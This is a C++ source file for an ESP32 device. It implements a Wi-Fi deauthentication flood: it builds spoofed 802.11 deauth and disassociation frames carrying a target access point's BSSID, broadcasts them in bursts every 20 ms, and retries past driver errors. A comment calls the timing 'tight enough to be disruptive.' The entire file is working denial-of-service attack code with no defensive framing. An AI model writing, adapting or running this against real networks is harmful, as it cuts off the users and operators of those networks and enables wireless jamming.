#include "DeauthFlood.h"
#include <WiFi.h>
#include <esp_wifi.h>
#include <string.h>
#include "../../Log.h"
#include "../../NetManager.h"

// Gap between bursts -- tight enough to be disruptive, loose enough that
// the UI task and button poller still get CPU. Each burst sends 3 deauth
// + 3 disassoc copies (Bruce-style).
namespace {
constexpr uint32_t BURST_GAP_MS = 20;

void fillMgmtFrame(uint8_t *frame, uint8_t subtypeFc, const uint8_t *bssid) {
  // subtypeFc: 0xC0 = deauth, 0xA0 = disassoc
  frame[0] = subtypeFc;
  frame[1] = 0x00;
  frame[2] = 0x3A;
  frame[3] = 0x01;
  memset(frame + 4, 0xFF, 6);  // broadcast DA
  memcpy(frame + 10, bssid, 6);
  memcpy(frame + 16, bssid, 6);
  frame[22] = 0xF0;
  frame[23] = 0xFF;
  frame[24] = 0x02;  // reason: previous auth no longer valid
  frame[25] = 0x00;
}

esp_err_t rawTx(const uint8_t *frame) {
  // parkRadio() must have dropped STA first; en_sys_seq=false fails while
  // associated (ESP_ERR_INVALID_ARG).
  esp_err_t err = esp_wifi_80211_tx(WIFI_IF_STA, frame, 26, false);
  if (err == ESP_ERR_INVALID_ARG) {
    err = esp_wifi_80211_tx(WIFI_IF_STA, frame, 26, true);
  }
  if (err == ESP_ERR_NO_MEM) {
    vTaskDelay(pdMS_TO_TICKS(1));
    err = esp_wifi_80211_tx(WIFI_IF_STA, frame, 26, false);
  }
  return err;
}

void txFrame(const uint8_t *frame) {
  for (int i = 0; i < 3; i++) {
    esp_err_t err = rawTx(frame);
    if (err != ESP_OK) {
      static uint32_t lastLogMs = 0;
      if (millis() - lastLogMs > 2000) {
        lastLogMs = millis();
        Log::warn("DeauthFlood: TX fail: %s", esp_err_to_name(err));
      }
      return;
    }
  }
}
}  // namespace

void DeauthFlood::begin(const uint8_t *bssid, const char *ssid, uint8_t channel) {
  memcpy(bssid_, bssid, 6);
  strlcpy(ssid_, ssid && ssid[0] ? ssid : "hidden", sizeof(ssid_));
  channel_ = channel < 1 ? 1 : (channel > 14 ? 14 : channel);
  framesSent_ = 0;
  lastTxMs_ = 0;
  active_ = true;
  Net::parkRadio();
  esp_wifi_set_channel(channel_, WIFI_SECOND_CHAN_NONE);
  Log::info("DeauthFlood: start '%s' CH%02d", ssid_, channel_);
}

void DeauthFlood::end() {
  if (!active_) return;
  active_ = false;
  Net::unparkRadio();
  Log::info("DeauthFlood: stop after %lu frames", (unsigned long)framesSent_);
}

void DeauthFlood::sendBurst() {
  uint8_t deauth[26];
  uint8_t disassoc[26];
  fillMgmtFrame(deauth, 0xC0, bssid_);
  fillMgmtFrame(disassoc, 0xA0, bssid_);
  txFrame(deauth);
  txFrame(disassoc);
  framesSent_ += 6;
}

void DeauthFlood::tick() {
  if (!active_) return;
  if (millis() - lastTxMs_ < BURST_GAP_MS) return;
  lastTxMs_ = millis();
  // Re-assert channel each burst in case something else nudged the radio.
  esp_wifi_set_channel(channel_, WIFI_SECOND_CHAN_NONE);
  sendBurst();
}
